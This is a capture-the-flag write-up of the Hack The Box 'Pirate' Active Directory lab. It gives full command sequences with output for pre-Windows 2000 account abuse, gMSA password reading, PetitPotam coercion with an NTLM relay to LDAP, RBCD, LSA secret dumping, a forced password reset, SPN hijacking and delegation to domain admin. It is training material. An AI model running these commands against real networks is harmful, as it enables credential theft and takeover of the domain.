---
title: "HTB Pirate"
description: "An Active Directory lab involving legacy computer accounts, gMSA permissions, NTLM relay, RBCD, ACL abuse and Kerberos constrained delegation."
date: 2026-12-06
category: "write-ups"
platform: "hackthebox"
difficulty: "hard"
os: "windows"
thumbnail: "./assets/pirate.png"
tags:
  - active-directory
  - windows
  - gmsa
  - pre2k
  - ntlm-relay
  - rbcd
  - acl-abuse
  - spn-hijacking
authors:
  - cylx
draft: false
---

## Overview

| Information | Details |
| --- | --- |
| Machine | Pirate |
| Platform | Hack The Box |
| Operating System | Windows |
| Difficulty | Hard |
| Domain | `pirate.htb` |

The main concepts are legacy computer accounts, group Managed Service Accounts (gMSAs), NTLM relay, Resource-Based Constrained Delegation (RBCD), Active Directory access control lists (ACLs), and Service Principal Name (SPN) hijacking.

> **Note:** The lab supplies the `pentest` domain account as the starting identity. The original hostnames, arguments and lab addresses are retained; passwords, hashes, ticket secrets and flags are redacted. Command outputs are shortened to the relevant lines.

## Attack Path

```text
Low-privileged domain account (pentest)
  -> Legacy computer account (MS01$)
  -> gMSA password-reading permissions
  -> gMSA_ADFS_prod$ / remote access to DC01
  -> NTLM relay and RBCD on WEB01
  -> Administrative access to WEB01 / user flag
  -> Recovery of a.white credentials
  -> ForceChangePassword on a.white_adm
  -> WriteSPN + constrained delegation
  -> Administrative access to DC01 / root flag
```

## Reconnaissance

### Network Enumeration

The first step is to identify the exposed services using Nmap :

```bash
nmap 10.129.11.84 -sV -Pn
```

The scan revealed the following ports:

| Port | Service | Observation |
| --- | --- | --- |
| 53/tcp | DNS | Domain name resolution |
| 80/tcp, 443/tcp | HTTP, HTTPS | IIS 10.0 detected on HTTP |
| 88/tcp | Kerberos | Domain authentication |
| 135/tcp, 139/tcp, 445/tcp | RPC, NetBIOS, SMB | Windows networking |
| 389/tcp, 636/tcp | LDAP, LDAPS | Active Directory directory services |
| 464/tcp | kpasswd | Kerberos password change |
| 593/tcp | ncacn_http | RPC over HTTP |
| 2179/tcp | vmrdp? | Unconfirmed service identification |
| 3268/tcp, 3269/tcp | Global Catalog | Active Directory queries |

The combination of DNS, Kerberos, LDAP and Global Catalog services strongly indicated that the target is a domain controller. Subsequent authenticated LDAP enumeration identified it as `DC01` in the `pirate.htb` domain, running a Windows Server 2019-era build (17763).

### Enumerating gMSA Accounts

A group Managed Service Account is an Active Directory service identity whose password is managed automatically by the domain. Authorized principals can retrieve the managed password for the account.

NetExec's gMSA enumeration feature identifies two accounts :

```bash
nxc ldap 10.129.11.190 -u 'pentest' -p '<PENTEST_PASSWORD>' --gmsa
```

```text
Account: gMSA_ADCS_prod$
NTLM: <no read permissions>
PrincipalsAllowedToReadPassword: Domain Secure Servers

Account: gMSA_ADFS_prod$
NTLM: <no read permissions>
PrincipalsAllowedToReadPassword: Domain Secure Servers
```

The starting account could not retrieve either secret. However, the enumeration identified a useful relationship: members of `Domain Secure Servers` were authorized to read the managed passwords of both accounts.

### Enumerating Domain Secure Servers

The next step is to identify the members of the group:

```bash
nxc ldap 10.129.11.190 -u 'pentest' -p '<PENTEST_PASSWORD>' --group "Domain Secure Servers"
```

```text
MS01$
```

The only member is `MS01$`. This computer account is therefore the relevant identity for accessing the managed passwords.

## Initial Access

### Legacy Computer Accounts

Pre-created computer accounts are created in Active Directory before a computer joins the domain. Under certain legacy provisioning conditions, they can retain a predictable initial password derived from the computer name. This is not a property of all pre-created computer accounts.

BloodHound also showed a membership relationship between `MS01` and the `Pre-Windows 2000 Compatible Access` group.

![BloodHound showing MS01 membership in Pre-Windows 2000 Compatible Access](./assets/pre-windows-2000.png)

> **Note:** That membership was useful context, but it did not by itself prove the account had a predictable password.

NetExec's `pre2k` module checks the legacy accounts:

```bash
nxc ldap DC01.pirate.htb -u 'pentest' -p '<PENTEST_PASSWORD>' -M pre2k
```

```text
Pre-created computer account: MS01$
Pre-created computer account: EXCH01$
[+] Found 2 pre-created computer accounts.
[+] Successfully obtained TGT for ms01@pirate.htb
[+] Successfully obtained TGT for exch01@pirate.htb
```

The successful Kerberos Ticket-Granting Ticket (TGT) for `MS01$` demonstrated that the computer account could be authenticated. `EXCH01$` was also affected, but the password-reading permissions made `MS01$` the relevant identity for the attack path.

### Retrieving the gMSA Secrets

The gMSA enumeration is repeated using the Kerberos identity of `MS01$`. This time, the account has the required read permissions through its membership in `Domain Secure Servers`.

```bash
nxc ldap DC01.PIRATE.HTB -k --use-kcache --gmsa
```

```text
[+] PIRATE.HTB\ms01 from ccache
[*] Getting GMSA Passwords
Account: gMSA_ADCS_prod$
NTLM: [REDACTED]
Account: gMSA_ADFS_prod$
NTLM: [REDACTED]
```

This granted the computer account permission to retrieve the NT hashes.

### Remote Access to DC01

BloodHound showed that `gMSA_ADFS_prod$` was a member of `Remote Management Users`.

![BloodHound showing the gMSA account's Remote Management Users membership](./assets/remote-management-users.png)

This group permits remote management through WinRM. The original transcript records pass-the-hash authentication using Evil-WinRM-Py, followed by `whoami`:

```bash
evil-winrm-py --ip "10.129.13.171" --user "gMSA_ADFS_prod$" -H '<GMSA_ADFS_NT_HASH>'
```

```text
[*] Connecting to DC01:5985 as 'gMSA_ADFS_prod$'
PS C:\Users\gMSA_ADFS_prod$\Documents> whoami
pirate\gmsa_adfs_prod$
```

At this stage, remote access to the domain controller as the service account is confirmed.

## Lateral Movement

### Enumerating WEB01

The next host is `WEB01`, reachable at `192.168.100.2` on the lab's internal network.

```bash
nmap 192.168.100.2 -sV
```

| Port | Service |
| --- | --- |
| 80/tcp, 443/tcp | HTTP, HTTPS |
| 135/tcp, 139/tcp, 445/tcp | RPC, NetBIOS, SMB |
| 808/tcp, 1500/tcp, 1501/tcp | .NET Message Framing |

The next step is to assess whether authentication initiated by `WEB01` could be relayed to LDAP on `DC01`.

### Evaluating NTLM Relay Conditions

Authenticated LDAP enumeration of the domain controller reported:

```bash
nxc ldap DC01.pirate.htb -u 'pentest' -p '<PENTEST_PASSWORD>'
```

```text
DC01  LDAP  389  (signing:None) (channel binding:Never)
```

The WebDAV enumeration on `WEB01` reported:

```bash
nxc smb WEB01.PIRATE.HTB -u 'pentest' -p '<PENTEST_PASSWORD>' -M webdav
```

```text
WEB01  SMB  445  (signing:False) (SMBv1:None)
WebClient Service enabled
```

LDAP signing and LDAP channel binding are different protections. Signing protects the integrity of LDAP messages and is particularly relevant to the non-TLS LDAP relay path observed here. Channel binding ties authentication to a TLS connection and is relevant when using LDAPS. The absence of channel binding alone does not establish that an LDAP relay will succeed.

The enabled WebClient service supported the HTTP authentication path examined in this lab. 

### HTTP-to-LDAP Relay and RBCD

NTLM relay forwards authentication to another service. In this case, the goal was to have the directory accept authentication originating from the `WEB01$` computer account.

The relay is divided into three stages:

#### DNS Record

The `COER01` record points to the lab attacker address.

```bash
dnstool.py -u 'pirate.htb\pentest' -p '<PENTEST_PASSWORD>' -r COER01 -a add -t A -d 10.10.16.17 10.129.13.171
```

```text
[+] Bind OK
[-] Adding new record
[+] LDAP operation completed successfully
```

#### Relay Setup

LDAP is the target of the relay:

```bash
ntlmrelayx -t ldap://10.129.13.171 --no-da --no-acl --delegate-access
```

#### Authentication Coercion

PetitPotam initiates the authentication attempt:

```bash
petitpotam.py -d "pirate.htb" -u "pentest" -p '<PENTEST_PASSWORD>' "COER01@80/test" 192.168.100.2
```

The output confirms that authentication as `WEB01$` was accepted, a new computer account was created, and delegation rights were modified.

```text
(HTTP): Authenticating connection from PIRATE/WEB01$ ... SUCCEED
Adding new computer with username: XDAOSTYL$ and password: [REDACTED] result: OK
Delegation rights modified successfully!
XDAOSTYL$ can now impersonate users on WEB01$ via S4U2Proxy
```

RBCD is controlled by the `msDS-AllowedToActOnBehalfOfOtherIdentity` attribute on the resource account. It specifies which principals are trusted to act on behalf of users when accessing services associated with that resource.

The relay established an RBCD relationship on `WEB01$` for the newly created computer account.

### Administrative Access to WEB01

A Kerberos service ticket is requested using Impacket's `getST.py`. The output shows a successful S4U2Self exchange followed by S4U2Proxy, with a ticket saved for `Administrator` to the CIFS service on `WEB01`.

```bash
getST.py -spn CIFS/"WEB01.pirate.htb" -impersonate Administrator -dc-ip "10.129.13.171" "pirate.htb"/"XDAOSTYL$":'<MACHINE_PASSWORD>'
```

```text
[*] Getting TGT for user
[*] Impersonating Administrator
[*] Requesting S4U2self
[*] Requesting S4U2Proxy
[*] Saving ticket in Administrator@CIFS_WEB01.pirate.htb@PIRATE.HTB.ccache
```

The relevant distinction is that S4U2Self lets a service obtain a ticket to itself on behalf of a user, while S4U2Proxy allows a service to obtain a ticket to another service on behalf of that user when the applicable delegation policy permits it.

Subsequent SMB authentication using the ticket was reported as administrative on `WEB01`.

```bash
nxc smb WEB01.PIRATE.HTB -k --use-kcache --lsa
```

```text
[+] pirate.htb\Administrator from ccache (admin)
[*] Dumping LSA secrets
PIRATE\a.white:[REDACTED]
[+] Dumped 12 LSA secrets
```

The LSA output contained multiple types of sensitive material, including cached domain logon verifiers and a plaintext credential for `a.white`. The plaintext credential, rather than a cached logon verifier, was the useful result for the next stage.

The `user.txt` flag is recovered from `a.white`'s desktop through his session on `WEB01`.

```powershelt
PS C:\Users\Administrator\Documents> type ..\..\a.white\Desktop\user.txt
[REDACTED]
```

## Privilege Escalation

### Enumerating Active Directory ACLs

After recovery of the `a.white` credential, BloodHound reveals three relevant access control relationships.

#### ForceChangePassword

`a.white` had a `ForceChangePassword` edge to `a.white_adm`.

![BloodHound showing ForceChangePassword from a.white to a.white_adm](./assets/force-change-password.png)

This extended right allows the holder to reset the target account's password without knowing its current password.

#### WriteSPN

`a.white_adm` was a member of the `IT` group, which had `WriteSPN` relationships to `DC01`, `WEB01` and `MS01`.

![BloodHound showing IT group WriteSPN permissions on computer objects](./assets/write-spn.png)

An SPN identifies a service instance and associates it with the Active Directory account under which that service is registered. Control over an account's SPNs can therefore affect how the Key Distribution Center (KDC) resolves the identity of a requested service.

#### AllowedToDelegate

Finally, `a.white_adm` had an `AllowedToDelegate` edge toward `WEB01`.

![BloodHound showing constrained delegation from a.white_adm to WEB01](./assets/allowed-to-delegate.png)

This relationship represents Kerberos constrained delegation. Unlike the earlier RBCD relationship, this final stage involved delegation configured on the delegating identity rather than the resource's RBCD attribute.

> **Key finding:** The important finding was the combination of these permissions: the account could modify service identities and also had a constrained delegation relationship involving one of those identities.

### ForceChangePassword Abuse

The password reset is performed with bloodyAD:

```bash
bloodyAD --host 10.129.13.171 -d pirate.htb -u a.white -p '<A_WHITE_PASSWORD>' set password 'a.white_adm' '<NEW_PASSWORD>'
```

```text
[+] Password changed successfully!
```

The successful reset grants control of `a.white_adm`.

### SPN Hijacking

The existing SPNs are removed from `WEB01$`:

```bash
addspn.py -t WEB01$ -u 'pirate.htb'\\'a.white_adm' -p '<NEW_PASSWORD>' --clear DC01.pirate.htb
```

```text
[+] Bind OK
[+] Found modification target
[+] Printing object before clearing
[+] SPN Modified successfully
```

The SPN `HTTP/WEB01.pirate.htb` is then reassigned to `DC01$`:

```bash
addspn.py -t DC01$ -u 'pirate.htb'\\'a.white_adm' -p '<NEW_PASSWORD>' --spn 'HTTP/WEB01.pirate.htb' DC01.pirate.htb
```

```text
[+] Bind OK
[+] Found modification target
[+] SPN Modified successfully
```

This changes which directory account the KDC associates with the SPN.

The key security concept is that Kerberos tickets are encrypted using key material associated with the account that owns the requested SPN. A delegated service identity and the account that currently owns its SPN are related but distinct concepts. In this lab, the ability to change that association undermined the intended delegation boundary.

### Kerberos Delegation

Impacket reported a successful S4U2Self and S4U2Proxy exchange on behalf of `Administrator`, followed by a service substitution and the creation of a CIFS ticket for `DC01`.

```bash
getST.py "pirate.htb"/"a.white_adm":'<NEW_PASSWORD>' -spn "HTTP/WEB01.pirate.htb" -impersonate Administrator -altservice "cifs/DC01.pirate.htb" -dc-ip 10.129.12.202
```

```text
[*] Impersonating Administrator
[*] Requesting S4U2self
[*] Requesting S4U2Proxy
[*] Changing service from HTTP/WEB01.pirate.htb@PIRATE.HTB to cifs/DC01.pirate.htb@PIRATE.HTB
[*] Saving ticket in Administrator@cifs_DC01.pirate.htb@PIRATE.HTB.ccache
```

A saved ticket alone would not have been enough to establish success. The following authentication result confirmed that the domain controller accepted the ticket and granted administrative access.

```bash
nxc smb DC01.PIRATE.HTB -k --use-kcache
```

```text
DC01  SMB  445  [+] pirate.htb\Administrator from ccache (admin)
```

### Final Access to DC01

The subsequent LSA secrets output included a plaintext credential for `PIRATE\Administrator`. The recorded command output explicitly identifies LSA secrets rather than a SAM extraction.

```bash
nxc smb DC01.PIRATE.HTB -k --use-kcache --lsa 
```

```text
SMB DC01.PIRATE.HTB 445 DC01 [+] pirate.htb\Administrator from ccache (admin)
SMB DC01.PIRATE.HTB 445 DC01 [*] Dumping LSA secrets
```

A subsequent WinRM session as `Administrator` confirmed access to `root.txt` on the Administrator desktop.

```bash
evil-winrm-py -i "10.129.12.202" -u Administrator -H '<ADMIN_NT_HASH>'
```

```text
[*] Connecting to DC01:5985 as 'Administrator'
PS C:\Users\Administrator\Desktop> cat root.txt
[REDACTED]
```

Both flags were recovered in the authorized lab. Their values and the recovered credentials are omitted from this public write-up.


## References

- [Hack The Box — Pirate](https://app.hackthebox.com/machines/Pirate)
- [NetExec documentation](https://www.netexec.wiki/)
